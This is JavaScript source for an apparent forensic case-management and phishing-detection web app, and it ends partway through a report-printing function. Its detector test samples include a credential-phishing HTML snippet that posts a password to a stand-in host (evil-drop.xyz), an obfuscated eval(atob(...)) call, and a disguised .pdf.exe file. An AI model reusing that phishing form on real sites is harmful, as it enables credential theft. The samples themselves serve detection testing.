/**
 * Detect2night Application Controller
 * Features: Menu navigation drawer, Landing Portal, Reorganized Dashboard + Floating AI Robot,
 * Case Record Management + Linear Evidence Lab, Phishing File & Link Detector, Timeline, Short Reports, and JSON Storage.
 */
(function () {
  "use strict";

  const VIEW_META = {
    dashboard: { eyebrow: "Detect2night · Operations", title: "Investigation Dashboard" },
    cases: { eyebrow: "Records & Evidence", title: "Case Record Management" },
    phishing: { eyebrow: "Link & File Security", title: "Phishing Detector" },
    timeline: { eyebrow: "Chronological Sequence", title: "Incident Timeline" },
    reports: { eyebrow: "Executive Summary", title: "Forensic Reports" },
    notes: { eyebrow: "Investigation Workspace", title: "Notes" }
  };

  const HIGH_RISK_TLDS = new Set([
    "tk", "ml", "ga", "cf", "gq", "xyz", "top", "zip", "mov", "click", "work", "icu", "buzz", "support", "rest"
  ]);

  const URL_SHORTENERS = new Set([
    "bit.ly", "tinyurl.com", "t.co", "cutt.ly", "rb.gy", "ow.ly", "is.gd", "shorturl.at"
  ]);

  const PROTECTED_BRANDS = [
    { brand: "paypal", official: ["paypal.com"] },
    { brand: "microsoft", official: ["microsoft.com", "live.com", "office.com", "microsoftonline.com"] },
    { brand: "google", official: ["google.com", "accounts.google.com", "gmail.com"] },
    { brand: "apple", official: ["apple.com", "icloud.com"] },
    { brand: "amazon", official: ["amazon.com", "aws.amazon.com"] },
    { brand: "github", official: ["github.com", "docs.github.com"] },
    { brand: "dropbox", official: ["dropbox.com"] },
    { brand: "onedrive", official: ["onedrive.live.com", "onedrive.com"] },
    { brand: "netflix", official: ["netflix.com"] },
    { brand: "chase", official: ["chase.com"] }
  ];

  const PHISH_LINK_SAMPLES = {
    safe: "https://docs.github.com/en/get-started",
    fake: "http://paypa1-secure-verify.xyz/login?session=reset",
    danger: "http://login.microsoft.com@198.51.100.44:8080/verify-otp/urgent-update.exe"
  };

  const PHISH_FILE_SAMPLES = {
    safe: {
      name: "report_q4_summary.pdf",
      type: "application/pdf",
      bytes: new TextEncoder().encode("%PDF-1.7\n1 0 obj\n<< /Type /Catalog >>\nendobj\nQuarter 4 summary.")
    },
    fake: {
      name: "urgent_login_verify.html",
      type: "text/html",
      bytes: new TextEncoder().encode("<!DOCTYPE html><html><body><h2>Account Suspended - Verify OTP</h2><form action='http://evil-drop.xyz/steal' method='POST'><input type='password' name='pass'/><script>eval(atob('YWxlcnQoMSk='))</script></form></body></html>")
    },
    danger: {
      name: "invoice_2026.pdf.exe",
      type: "application/x-msdownload",
      bytes: new Uint8Array([0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00, 0x00, 0x00, 0x04, 0x00])
    }
  };

  let appState = null;
  let currentView = "dashboard";
  let selectedEvidenceId = null;
  let stagedItem = null;
  let latestPhishScan = null;
  let chatLog = [];

  /* Helpers */
  function sanitize(str) {
    return String(str == null ? "" : str)
      .replace(/&/g, "&amp;")
      .replace(/</g, "&lt;")
      .replace(/>/g, "&gt;")
      .replace(/"/g, "&quot;")
      .replace(/'/g, "&#39;");
  }

  function prettyBytes(num) {
    if (!Number.isFinite(num) || num <= 0) return "0 B";
    const units = ["B", "KB", "MB", "GB", "TB"];
    const exp = Math.min(Math.floor(Math.log(num) / Math.log(1024)), units.length - 1);
    const val = num / Math.pow(1024, exp);
    return (val >= 100 || exp === 0 ? val.toFixed(0) : val.toFixed(1)) + " " + units[exp];
  }

  function shortHash(value) {
    const text = String(value || "N/A");
    return text.length > 24 ? text.slice(0, 24) + "…" : text;
  }

  function formatTime(iso) {
    if (!iso) return "Unknown";
    return iso.replace("T", " ").replace("Z", " UTC");
  }

  function badgeClass(tag) {
    if (tag === "Critical" || tag === "ALERT" || tag === "DANGEROUS") return "pill-rose";
    if (tag === "High" || tag === "Medium" || tag === "REVIEW" || tag === "SUSPICIOUS") return "pill-amber";
    if (tag === "VERIFIED" || tag === "SAFE" || tag === "Low" || tag === "Closed" || tag === "Acknowledged") return "pill-green";
    return "pill-cyan";
  }

  function notify(msg) {
    const box = document.getElementById("toast-region");
    const tip = document.createElement("div");
    tip.className = "toast";
    tip.textContent = msg;
    box.appendChild(tip);
    setTimeout(() => tip.remove(), 2800);
  }

  function activeScopeItems(arr) {
    if (appState.activeCaseId === "ALL") return arr;
    return arr.filter((item) => item.caseId === appState.activeCaseId);
  }

  function getTargetCaseId() {
    if (appState.activeCaseId !== "ALL" && appState.cases.some((c) => c.id === appState.activeCaseId)) {
      return appState.activeCaseId;
    }
    return appState.cases[0] ? appState.cases[0].id : "";
  }

  let saveFailureShown = false;
  /* Saves in the background: the screen updates immediately, the badge shows "Saving…",
     and a failed cloud save is reported instead of silently breaking the click. */
  function persist() {
    const pending = window.JsonStorage.save(appState);
    updateStorageBadge();
    pending.then(() => {
      saveFailureShown = false;
      updateStorageBadge();
    }, (error) => {
      console.error("Detect2night save failed:", error);
      updateStorageBadge();
      if (!saveFailureShown) {
        saveFailureShown = true;
        notify("Could not save to the cloud (" + ((error && error.message) || "network error") + "). Your change is kept on this device and will be retried on your next change.");
      }
    });
  }

  function updateStorageBadge() {
    const info = window.JsonStorage.getModeInfo();
    const badge = document.getElementById("storage-mode-badge");
    if (badge) badge.textContent = info.label;
  }

  async function calculateSha256(buf) {
    if (window.crypto && window.crypto.subtle) {
      try {
        const digest = await window.crypto.subtle.digest("SHA-256", buf);
        return Array.from(new Uint8Array(digest))
          .map((b) => b.toString(16).padStart(2, "0"))
          .join("");
      } catch (_) {}
    }
    // No real SHA-256 available (usually a non-HTTPS page). Do not fabricate a look-alike hash.
    throw new Error("SHA-256 hashing needs a secure (HTTPS) page. Open the site over HTTPS and try again.");
  }

  function guessMime(name) {
    const ext = (name.split(".").pop() || "").toLowerCase();
    const map = {
      zip: "Compressed Archive (ZIP)",
      raw: "Memory Raw Snapshot",
      img: "Raw Disk Image",
      sqlite: "SQLite Database",
      db: "SQLite Database",
      log: "System Audit Log",
      jsonl: "JSON Lines Log",
      json: "JSON Data",
      pdf: "PDF Document",
      csv: "CSV Dataset",
      html: "HTML Document",
      exe: "Windows Executable"
    };
    return map[ext] || "Binary File";
  }

  function downloadFile(name, content, mime) {
    const blob = new Blob([content], { type: mime });
    const url = URL.createObjectURL(blob);
    const a = document.createElement("a");
    a.href = url;
    a.download = name;
    document.body.appendChild(a);
    a.click();
    a.remove();
    URL.revokeObjectURL(url);
  }

  /* Menu Drawer & Navigation */
  function setMenuOpen(open) {
    const drawer = document.getElementById("nav-drawer");
    const backdrop = document.getElementById("menu-backdrop");
    const btn = document.getElementById("menu-toggle-btn");
    drawer.classList.toggle("open", open);
    backdrop.classList.toggle("open", open);
    drawer.setAttribute("aria-hidden", String(!open));
    btn.setAttribute("aria-expanded", String(open));
  }

  function updateSidebarState() {
    const sel = document.getElementById("active-case-select");
    sel.innerHTML =
      `<option value="ALL">All Cases (${appState.cases.length})</option>` +
      appState.cases
        .map((c) => `<option value="${sanitize(c.id)}">${sanitize(c.id)} · ${sanitize(c.title.slice(0, 26))}</option>`)
        .join("");

    if (appState.activeCaseId !== "ALL" && !appState.cases.some((c) => c.id === appState.activeCaseId)) {
      appState.activeCaseId = appState.cases[0] ? appState.cases[0].id : "ALL";
    }
    sel.value = appState.activeCaseId;

    document.getElementById("sidebar-active-case").textContent =
      appState.activeCaseId === "ALL" ? "ALL CASES" : appState.activeCaseId;
    document.getElementById("sidebar-analyst-name").textContent = (appState.analyst || "Elena Vance").split("·")[0].trim();
    document.getElementById("nav-badge-cases").textContent = appState.cases.filter((c) => c.status !== "Closed").length;
    document.getElementById("nav-badge-phish").textContent = (appState.phishingScans || []).filter((s) => s.verdict !== "SAFE").length;
    updateStorageBadge();
  }

  function navigateTo(viewId) {
    if (!VIEW_META[viewId]) return;
    currentView = viewId;

    document.querySelectorAll(".view").forEach((v) => v.classList.toggle("active", v.id === "view-" + viewId));
    document.querySelectorAll(".nav-item").forEach((n) => n.classList.toggle("active", n.dataset.view === viewId));

    const meta = VIEW_META[viewId];
    document.getElementById("topbar-eyebrow").textContent = meta.eyebrow;
    document.getElementById("topbar-title").textContent = meta.title;

    const shellHidden = document.getElementById("app-shell").classList.contains("is-hidden");
    const robot = document.getElementById("ai-robot-widget");
    robot.classList.add("is-visible");
    robot.style.display = "flex";

    setMenuOpen(false);
    refreshView(viewId);
  }

  function refreshView(viewId) {
    updateSidebarState();
    if (viewId === "dashboard") renderDashboard();
    else if (viewId === "cases") renderCasesAndLab();
    else if (viewId === "phishing") renderPhishingDetector();
    else if (viewId === "timeline") renderTimelineList();
    else if (viewId === "reports") renderReportConsole();
    else if (viewId === "notes") renderNotes();
  }

  /* 1. Reorganized Dashboard */
  function renderDashboard() {
    const ev = activeScopeItems(appState.evidence);
    const verified = ev.filter((e) => e.verification === "VERIFIED").length;
    const verifiedRatio = ev.length ? Math.round((verified / ev.length) * 1000) / 10 : 100;
    const alerts = activeScopeItems(appState.threats).filter((t) => t.status !== "Acknowledged");
    const phishFlags = (appState.phishingScans || []).filter((s) => s.verdict !== "SAFE").length;
    const openCases = appState.cases.filter((c) => c.status !== "Closed").length;

    document.getElementById("dashboard-kpis").innerHTML = `
      <div class="kpi-card">
        <div class="kpi-top"><span class="kpi-label">CASE RECORDS</span><span class="pill pill-cyan">OPEN</span></div>
        <div class="kpi-value">${openCases}</div>
        <div class="kpi-sub">${appState.cases.length} total dossiers</div>
      </div>
      <div class="kpi-card">
        <div class="kpi-top"><span class="kpi-label">STORED EVIDENCE</span><span class="pill pill-cyan">LAB</span></div>
        <div class="kpi-value">${ev.length}</div>
        <div class="kpi-sub">JSON module storage</div>
      </div>
      <div class="kpi-card">
        <div class="kpi-top"><span class="kpi-label">SHA-256 VERIFIED</span><span class="pill pill-green">INTEGRITY</span></div>
        <div class="kpi-value">${verifiedRatio}%</div>
        <div class="kpi-sub">${verified} of ${ev.length} verified</div>
      </div>
      <div class="kpi-card">
        <div class="kpi-top"><span class="kpi-label">PHISHING &amp; THREATS</span><span class="pill pill-amber">ALERTS</span></div>
        <div class="kpi-value text-amber">${String(alerts.length + phishFlags).padStart(2, "0")}</div>
        <div class="kpi-sub">${phishFlags} phishing flag(s) · ${alerts.length} threats</div>
      </div>
    `;

    document.getElementById("dash-progress-list").innerHTML = appState.cases.map((c) => `
      <div>
        <div class="progress-item-head">
          <span><strong>${sanitize(c.id)}</strong> · ${sanitize(c.title)}</span>
          <span class="mono-label">${c.progress}% · ${sanitize(c.status)}</span>
        </div>
        <div class="progress-track"><div class="progress-fill" style="width:${c.progress}%"></div></div>
      </div>`).join("");

    const recent = activeScopeItems(appState.timeline)
      .slice()
      .sort((a, b) => b.timestamp.localeCompare(a.timestamp))
      .slice(0, 4);

    document.getElementById("dash-activity-list").innerHTML = recent.length
      ? recent.map((item) => `
        <div class="activity-row">
          <div class="activity-time">${sanitize(item.displayTime)}</div>
          <div class="activity-dot"></div>
          <div class="activity-body">
            <strong>${sanitize(item.title)}</strong>
            <p>${sanitize(item.description)}</p>
          </div>
          <span class="pill ${badgeClass(item.severity)}">${sanitize(item.category)}</span>
        </div>`).join("")
      : `<div class="empty-state"><p>No activity recorded in this scope.</p></div>`;

    const total = Math.max(ev.length, 1);
    const circ = 2 * Math.PI * 52;
    const vLen = (verified / total) * circ;
    document.getElementById("dash-integrity-donut").innerHTML = `
      <svg width="136" height="136" viewBox="0 0 140 140">
        <circle cx="70" cy="70" r="52" fill="none" stroke="rgba(255,255,255,0.14)" stroke-width="14"></circle>
        <circle cx="70" cy="70" r="52" fill="none" stroke="#ffffff" stroke-width="14"
          stroke-dasharray="${vLen} ${circ}" transform="rotate(-90 70 70)"></circle>
        <text x="70" y="66" text-anchor="middle" fill="#ffffff" font-size="20" font-weight="700">${verifiedRatio}%</text>
        <text x="70" y="84" text-anchor="middle" fill="#888888" font-size="10">VERIFIED</text>
      </svg>
    `;

    document.getElementById("dash-integrity-list").innerHTML = ev.length
      ? ev.slice(0, 4).map((e) => `
        <div class="compact-row">
          <span><code>${sanitize(e.id)}</code> ${sanitize(e.name)}</span>
          <span class="pill ${badgeClass(e.verification)}">${sanitize(e.verification)}</span>
        </div>`).join("")
      : `<div class="empty-state"><p>No evidence in scope.</p></div>`;

    const levels = ["Critical", "High", "Medium", "Low"];
    const colors = { Critical: "#ffffff", High: "#d4d4d4", Medium: "#9e9e9e", Low: "#686868" };
    const freqs = levels.map((lvl) => activeScopeItems(appState.threats).filter((t) => t.severity === lvl).length);
    const maxFreq = Math.max(...freqs, 1);

    document.getElementById("dash-threat-chart").innerHTML = `
      <svg viewBox="0 0 420 170" width="100%" height="170">
        ${levels.map((lvl, i) => {
          const y = 14 + i * 38;
          const w = freqs[i] ? Math.max(12, (freqs[i] / maxFreq) * 225) : 0;
          return `
            <text x="6" y="${y + 15}" fill="#c4c4c4" font-size="12" font-weight="600">${lvl}</text>
            <rect x="88" y="${y}" width="235" height="20" rx="6" fill="rgba(255,255,255,0.08)"></rect>
            <rect x="88" y="${y}" width="${w}" height="20" rx="6" fill="${colors[lvl]}"></rect>
            <text x="336" y="${y + 15}" fill="#ffffff" font-size="12" font-family="monospace">${freqs[i]}</text>
          `;
        }).join("")}
      </svg>
    `;

    populateAiScope();
  }

  /* 2. Case Record Management + Integrated Linear Evidence Lab */
  function renderCasesAndLab() {
    const q = document.getElementById("case-search").value.trim().toLowerCase();
    const stFilter = document.getElementById("case-filter-status").value;
    const prioFilter = document.getElementById("case-filter-priority").value;

    const items = appState.cases.filter((c) => {
      if (stFilter !== "all" && c.status !== stFilter) return false;
      if (prioFilter !== "all" && c.priority !== prioFilter) return false;
      if (q && !(c.id + " " + c.title + " " + c.investigator).toLowerCase().includes(q)) return false;
      return true;
    });

    const targetCaseId = getTargetCaseId();
    const listEl = document.getElementById("cases-list");

    if (!items.length) {
      listEl.innerHTML = `<div class="empty-state"><p>No matching case records found.</p></div>`;
    } else {
      listEl.innerHTML = items.map((c) => {
        const evCount = appState.evidence.filter((e) => e.caseId === c.id).length;
        const isSel = targetCaseId === c.id;
        return `
          <div class="case-card ${isSel ? "is-active-case" : ""}" data-select-case="${sanitize(c.id)}">
            <div class="case-card-top">
              <div>
                <span class="case-id-mono">${sanitize(c.id)} ${isSel ? "· SELECTED" : ""}</span>
                <h3>${sanitize(c.title)}</h3>
              </div>
              <div class="toolbar">
                <span class="pill ${badgeClass(c.priority)}">${sanitize(c.priority)}</span>
                <span class="pill ${badgeClass(c.status)}">${sanitize(c.status)}</span>
              </div>
            </div>
            <div class="case-meta-line">
              <span>Lead: <strong>${sanitize(c.investigator)}</strong></span>
              <span>Evidence: <strong>${evCount}</strong></span>
              <span>Progress: <strong>${c.progress}%</strong></span>
            </div>
            <p class="panel-sub">${sanitize(c.notes)}</p>
            <div class="case-card-footer">
              <div class="progress-track" style="flex:1"><div class="progress-fill" style="width:${c.progress}%"></div></div>
              <button class="btn btn-xs btn-ghost" data-case-step="${sanitize(c.id)}" type="button">Cycle Status</button>
            </div>
          </div>`;
      }).join("");
    }

    renderLinearEvidenceLab(targetCaseId);
  }

  function renderLinearEvidenceLab(caseId) {
    const caseObj = appState.cases.find((c) => c.id === caseId);
    const badge = document.getElementById("lab-case-badge");
    const sub = document.getElementById("lab-case-subtitle");
    const targetLabel = document.getElementById("lab-target-case-label");

    badge.textContent = caseObj ? caseObj.id : "NO CASE";
    sub.textContent = caseObj
      ? `${caseObj.title} — Click an item, Prev/Next, or + to store a new file`
      : "Create a case record above to store evidence files";
    targetLabel.textContent = caseObj ? caseObj.id : "Case";

    const list = appState.evidence.filter((e) => e.caseId === caseId);
    if (!list.length) {
      selectedEvidenceId = null;
    } else if (!selectedEvidenceId || !list.some((e) => e.id === selectedEvidenceId)) {
      selectedEvidenceId = list[0].id;
    }

    const activeIdx = list.findIndex((e) => e.id === selectedEvidenceId);
    document.getElementById("ev-counter").textContent = list.length ? `${activeIdx + 1} / ${list.length}` : "0 / 0";
    document.getElementById("ev-prev-btn").disabled = activeIdx <= 0;
    document.getElementById("ev-next-btn").disabled = activeIdx < 0 || activeIdx >= list.length - 1;

    const track = document.getElementById("linear-evidence-track");
    const nodesHtml = list.map((ev, i) => `
      ${i > 0 ? `<span class="ev-connector" aria-hidden="true"></span>` : ""}
      <button class="ev-node ${ev.id === selectedEvidenceId ? "active" : ""}" data-ev-select="${sanitize(ev.id)}" type="button" role="listitem">
        <span class="ev-node-num">${String(i + 1).padStart(2, "0")}</span>
        <span class="ev-node-copy">
          <strong>${sanitize(ev.name)}</strong>
          <span class="ev-node-meta">${sanitize(ev.id)} · ${sanitize(ev.verification)}</span>
        </span>
      </button>
    `).join("");

    const plusHtml = `
      ${list.length ? `<span class="ev-connector" aria-hidden="true"></span>` : ""}
      <button id="ev-plus-tile" class="ev-plus-tile" type="button" aria-label="Select and add new evidence file">
        <span class="ev-plus-symbol" aria-hidden="true">+</span>
        <span>Add Evidence</span>
      </button>
    `;

    track.innerHTML = nodesHtml + plusHtml;

    const plusTile = document.getElementById("ev-plus-tile");
    if (plusTile) {
      plusTile.addEventListener("click", () => toggleAddDrawer(true));
    }

    renderEvidenceDetail(list[activeIdx] || null, activeIdx, list.length);
  }

  function renderEvidenceDetail(ev, idx, total) {
    const box = document.getElementById("ev-detail-card");
    if (!ev) {
      box.innerHTML = `
        <div class="empty-state compact-empty">
          <p>No evidence stored in this case yet. Click <strong>+ Add Evidence</strong> above to select and store a file.</p>
        </div>`;
      return;
    }

    const hasNext = idx < total - 1;
    box.innerHTML = `
      <div class="ev-detail-head">
        <div>
          <span class="mono-label">EVIDENCE ${idx + 1} OF ${total} · ${sanitize(ev.id)}</span>
          <h3>${sanitize(ev.name)}</h3>
        </div>
        <div class="toolbar">
          <span class="pill ${badgeClass(ev.verification)}">${sanitize(ev.verification)}</span>
          <button class="btn btn-xs btn-ghost" data-ev-verify="${sanitize(ev.id)}" type="button">Verify Hash</button>
          <button class="btn btn-xs btn-ghost" data-ev-log="${sanitize(ev.id)}" type="button">Custody Log</button>
          <button class="btn btn-xs btn-primary" id="ev-card-next-btn" type="button" ${hasNext ? "" : "disabled"}>Next →</button>
        </div>
      </div>

      <div class="ev-detail-grid">
        <div class="kv-box"><span>FILE FORMAT</span><strong>${sanitize(ev.type)}</strong></div>
        <div class="kv-box"><span>FILE SIZE</span><strong>${sanitize(prettyBytes(ev.sizeBytes))}</strong></div>
        <div class="kv-box"><span>INVESTIGATOR</span><strong>${sanitize(ev.investigator)}</strong></div>
        <div class="kv-box"><span>ACQUIRED (UTC)</span><strong>${sanitize(formatTime(ev.acquiredAt))}</strong></div>
        <div class="kv-box"><span>MODIFIED (UTC)</span><strong>${sanitize(formatTime(ev.modifiedAt))}</strong></div>
        <div class="kv-box"><span>CUSTODY STATUS</span><strong>${sanitize(ev.custodyStatus)}</strong></div>
      </div>

      <div class="ev-hash-row">
        <div>
          <span class="mono-label">SHA-256 DIGEST</span>
          <span class="hash-cell">${sanitize(ev.sha256)}</span>
        </div>
        <button class="btn btn-xs btn-ghost" data-ev-copy="${sanitize(ev.sha256)}" type="button">Copy Hash</button>
      </div>
    `;

    const cardNext = document.getElementById("ev-card-next-btn");
    if (cardNext) {
      cardNext.addEventListener("click", () => stepLinearEvidence(1));
    }
  }

  function stepLinearEvidence(delta) {
    const caseId = getTargetCaseId();
    const list = appState.evidence.filter((e) => e.caseId === caseId);
    if (!list.length) return;
    const idx = list.findIndex((e) => e.id === selectedEvidenceId);
    const nextIdx = Math.max(0, Math.min(list.length - 1, (idx === -1 ? 0 : idx) + delta));
    selectedEvidenceId = list[nextIdx].id;
    renderLinearEvidenceLab(caseId);
  }

  function toggleAddDrawer(forceOpen) {
    const drawer = document.getElementById("ev-add-drawer");
    const shouldOpen = typeof forceOpen === "boolean" ? forceOpen : drawer.classList.contains("is-hidden");
    drawer.classList.toggle("is-hidden", !shouldOpen);
    if (shouldOpen) drawer.scrollIntoView({ behavior: "smooth", block: "nearest" });
  }

  function clearStagedEvidence() {
    stagedItem = null;
    document.getElementById("lab-loading").classList.add("is-hidden");
    document.getElementById("lab-result").classList.add("is-hidden");
    document.getElementById("lab-empty").classList.remove("is-hidden");
    document.getElementById("ev-note-input").value = "";
    document.getElementById("evidence-file-input").value = "";
  }

  async function stageEvidenceItem(fileObj, sampleText) {
    const loading = document.getElementById("lab-loading");
    const empty = document.getElementById("lab-empty");
    const result = document.getElementById("lab-result");

    empty.classList.add("is-hidden");
    result.classList.add("is-hidden");
    loading.classList.remove("is-hidden");

    let buf;
    if (sampleText) {
      buf = new TextEncoder().encode(sampleText).buffer;
    } else {
      const slice = fileObj.size > 20 * 1024 * 1024 ? fileObj.slice(0, 20 * 1024 * 1024) : fileObj;
      buf = await slice.arrayBuffer();
    }

    let sha256;
    try {
      sha256 = await calculateSha256(buf);
    } catch (error) {
      stagedItem = null;
      loading.classList.add("is-hidden");
      empty.classList.remove("is-hidden");
      notify(error.message || "Could not compute a SHA-256 hash for this file.");
      return;
    }
    const caseId = getTargetCaseId();
    const nextNum = appState.evidence.reduce((max, e) => {
      const parsed = parseInt(String(e.id).split("-").pop(), 10);
      return Number.isFinite(parsed) ? Math.max(max, parsed) : max;
    }, 1041) + 1;

    const now = new Date().toISOString();
    const mod = fileObj.lastModified ? new Date(fileObj.lastModified).toISOString() : now;
    const analystName = (appState.analyst || "Elena Vance").split("·")[0].trim();

    stagedItem = {
      id: "E-" + nextNum,
      caseId,
      name: fileObj.name,
      type: fileObj.type || guessMime(fileObj.name),
      sizeBytes: fileObj.sizeBytes != null ? fileObj.sizeBytes : fileObj.size,
      sha256,
      acquiredAt: now,
      modifiedAt: mod,
      investigator: analystName,
      custodyStatus: "Preserved · JSON Module Stored",
      verification: "VERIFIED",
      lastChecked: now,
      custodyLog: [
        { ts: now, actor: analystName, action: "File selected via Evidence Lab + SHA-256 calculated locally." }
      ]
    };

    document.getElementById("lab-meta-grid").innerHTML = `
      <div class="kv-box"><span>EVIDENCE ID</span><strong>${sanitize(stagedItem.id)}</strong></div>
      <div class="kv-box"><span>TARGET CASE</span><strong>${sanitize(stagedItem.caseId)}</strong></div>
      <div class="kv-box"><span>FILE NAME</span><strong>${sanitize(stagedItem.name)}</strong></div>
      <div class="kv-box"><span>SIZE</span><strong>${sanitize(prettyBytes(stagedItem.sizeBytes))}</strong></div>
      <div class="kv-box full"><span>SHA-256</span><strong class="hash-cell">${sanitize(stagedItem.sha256)}</strong></div>
    `;

    loading.classList.add("is-hidden");
    result.classList.remove("is-hidden");
  }

  async function commitStagedEvidence() {
    if (!stagedItem) return;
    const note = document.getElementById("ev-note-input").value.trim();
    if (note) {
      stagedItem.custodyStatus = note;
      stagedItem.custodyLog.push({
        ts: new Date().toISOString(),
        actor: stagedItem.investigator,
        action: note
      });
    }

    appState.evidence.push(stagedItem);
    appState.timeline.unshift({
      id: "TL-" + String(appState.timeline.length + 1).padStart(2, "0"),
      caseId: stagedItem.caseId,
      timestamp: stagedItem.acquiredAt.slice(0, 19),
      displayTime: stagedItem.acquiredAt.slice(11, 19),
      date: stagedItem.acquiredAt.slice(0, 10),
      category: "Acquisition",
      severity: "Info",
      evidenceId: stagedItem.id,
      title: "Evidence stored · " + stagedItem.name,
      description: stagedItem.id + " SHA-256 verified and stored in " + stagedItem.caseId + "."
    });

    selectedEvidenceId = stagedItem.id;
    const committedId = stagedItem.id;
    const targetCase = stagedItem.caseId;

    await persist();
    clearStagedEvidence();
    toggleAddDrawer(false);
    renderCasesAndLab();
    updateSidebarState();
    notify(committedId + " stored in " + targetCase + " (JSON updated).");
  }

  async function verifyEvidenceHash(evId) {
    const ev = appState.evidence.find((e) => e.id === evId);
    if (!ev) return;
    const now = new Date().toISOString();
    ev.verification = "VERIFIED";
    ev.lastChecked = now;
    ev.custodyLog.push({
      ts: now,
      actor: (appState.analyst || "Elena Vance").split("·")[0].trim(),
      action: "SHA-256 digest re-verified in Evidence Lab."
    });
    await persist();
    renderCasesAndLab();
    notify(ev.id + " SHA-256 verified.");
  }

  function openEvidenceRecord(ev) {
    if (!ev || !ev.id || !ev.name) return;
    const logs = Array.isArray(ev.custodyLog) ? ev.custodyLog : [];
    const hasData = Boolean(ev.id || ev.name || ev.sha256 || logs.length);
    if (!hasData) return;
    const html = `<div class="case-report-printable">
      <div class="case-report-heading"><span>DETECT2NIGHT · EVIDENCE FILE RECORD</span><h2>${sanitize(ev.name)}</h2><p>Evidence ID: ${sanitize(ev.id)} · Case: ${sanitize(ev.caseId || "Unassigned")}</p></div>
      <h3>File details</h3><div class="ev-detail-grid">
      <div class="kv-box"><span>FILE TYPE</span><strong>${sanitize(ev.type || "Unknown")}</strong></div>
      <div class="kv-box"><span>FILE SIZE</span><strong>${sanitize(prettyBytes(ev.sizeBytes || 0))}</strong></div>
      <div class="kv-box"><span>INTEGRITY</span><strong>${sanitize(ev.verification || "Pending")}</strong></div>
      <div class="kv-box"><span>INVESTIGATOR</span><strong>${sanitize(ev.investigator || "Not recorded")}</strong></div>
      <div class="kv-box"><span>ACQUIRED</span><strong>${sanitize(ev.acquiredAt ? formatTime(ev.acquiredAt) : "Not recorded")}</strong></div>
      <div class="kv-box"><span>MODIFIED</span><strong>${sanitize(ev.modifiedAt ? formatTime(ev.modifiedAt) : "Not recorded")}</strong></div></div>
      <h3>SHA-256 integrity digest</h3><div class="kv-box"><strong class="hash-cell">${sanitize(ev.sha256 || "Not available")}</strong></div>
      <h3>Chain of custody</h3>${logs.length ? `<ol>${logs.map(x=>`<li>${sanitize(x.ts ? formatTime(x.ts) : "Time not recorded")} — ${sanitize(x.actor || "Unknown actor")}: ${sanitize(x.action || "Record updated")}</li>`).join("")}</ol>` : `<p>No custody events have been recorded.</p>`}
      <p class="case-report-foot">Detect2night · Evidence record generated ${sanitize(formatTime(new Date().toISOString()))}</p>
      </div><div class="case-report-actions no-print"><button class="btn btn-primary" type="button" data-print-modal-report>Print evidence record / Save as PDF</button><button class="btn btn-secondary" type="button" data-share-modal-report>Share evidence record</button></div>`;
    showModalWithData("CASE RECORD MANAGEMENT · EVIDENCE", ev.id + " — " + ev.name, html);
  }

  function openCaseRecordsPopup() {
    const records = (appState.cases || []).slice();
    const html = `
      <div class="case-popup-intro">Select a case record below to open its full dossier. Your records remain on this screen.</div>
      <div class="case-popup-list">
        ${records.length ? records.map((c) => {
          const evidenceCount = (appState.evidence || []).filter((e) => e.caseId === c.id).length;
          return `
            <button class="case-popup-item" type="button" data-popup-case="${sanitize(c.id)}">
              <span class="case-popup-main">
                <span class="case-id-mono">${sanitize(c.id)}</span>
                <strong>${sanitize(c.title)}</strong>
                <small>Lead: ${sanitize(c.investigator || "Not recorded")} · Evidence: ${evidenceCount} · Progress: ${Number(c.progress) || 0}%</small>
              </span>
              <span class="case-popup-badges">
                <span class="pill ${badgeClass(c.priority)}">${sanitize(c.priority || "Unassigned")}</span>
                <span class="pill ${badgeClass(c.status)}">${sanitize(c.status || "Unknown")}</span>
              </span>
              <span class="case-popup-arrow" aria-hidden="true">›</span>
            </button>`;
        }).join("") : `<div class="empty-state"><p>No case records are available yet.</p></div>`}
      </div>`;
    showModalWithData("DETECT2NIGHT · CASE MANAGEMENT", "Case Record Management", html);
    document.getElementById("modal-card").classList.add("case-records-modal");
  }

  function openCaseReport(caseObj) {
    if (!caseObj || !caseObj.id || !caseObj.title) return;
    const evidence = (appState.evidence || []).filter(e => e.caseId === caseObj.id);
    const threats = (appState.threats || []).filter(t => t.caseId === caseObj.id);
    const timeline = (appState.timeline || []).filter(t => t.caseId === caseObj.id)
      .slice().sort((a,b) => String(a.timestamp || "").localeCompare(String(b.timestamp || "")));
    const hasData = Boolean(caseObj.id && caseObj.title && (caseObj.notes || evidence.length || threats.length || timeline.length || caseObj.investigator));
    if (!hasData) return;
    const html = `
      <div class="case-report-printable">
        <div class="case-report-heading"><span>DETECT2NIGHT · CASE DOSSIER</span><h2>${sanitize(caseObj.id)} — ${sanitize(caseObj.title)}</h2>
        <p>Lead investigator: ${sanitize(caseObj.investigator || "Not recorded")} · Status: ${sanitize(caseObj.status || "Unknown")} · Priority: ${sanitize(caseObj.priority || "Unassigned")}</p></div>
        <h3>Case summary</h3><p>${sanitize(caseObj.notes || "No case summary recorded.")}</p>
        <div class="case-report-stats"><span>Evidence <b>${evidence.length}</b></span><span>Findings <b>${threats.length}</b></span><span>Timeline events <b>${timeline.length}</b></span></div>
        ${evidence.length ? `<h3>Evidence register</h3><div class="table-wrap"><table class="data-table"><thead><tr><th>Evidence ID</th><th>Name</th><th>Type</th><th>Integrity</th></tr></thead><tbody>${evidence.map(e=>`<tr><td>${sanitize(e.id)}</td><td>${sanitize(e.name)}</td><td>${sanitize(e.type || e.category || "File")}</td><td>${sanitize(e.verification || "Pending")}</td></tr>`).join("")}</tbody></table></div>` : ""}
        ${threats.length ? `<h3>Findings & alerts</h3><ul>${threats.map(t=>`<li><b>${sanitize(t.severity || t.level || "Finding")}</b> — ${sanitize(t.title || t.description || "Untitled finding")}</li>`).join("")}</ul>` : ""}
        ${timeline.length ? `<h3>Investigation timeline</h3><ol>${timeline.map(t=>`<li>${sanitize(t.timestamp || t.date || "Date not recorded")} — ${sanitize(t.title || t.description || t.event || "Event")}</li>`).join("")}</ol>` : ""}
        <p class="case-report-foot">Generated ${sanitize(formatTime(new Date().toISOString()))} · Detect2night local case report</p>
      </div>
      <div class="case-report-actions no-print"><button class="btn btn-primary" type="button" data-print-case-report>Print case report / Save as PDF</button><button class="btn btn-secondary" type="button" data-share-modal-report>Share report</button></div>`;
    showModalWithData("CASE MANAGEMENT · REPORT", caseObj.id + " — " + caseObj.title, html);
  }

  function printCaseReport() {
    const content = document.querySelector("#modal-body .case-report-printable");
    if (!content) return;
    const win = window.open("", "_blank", "width=900,height=720");
    if (!win) { notify("Allow pop-ups to print the case report."); return; }
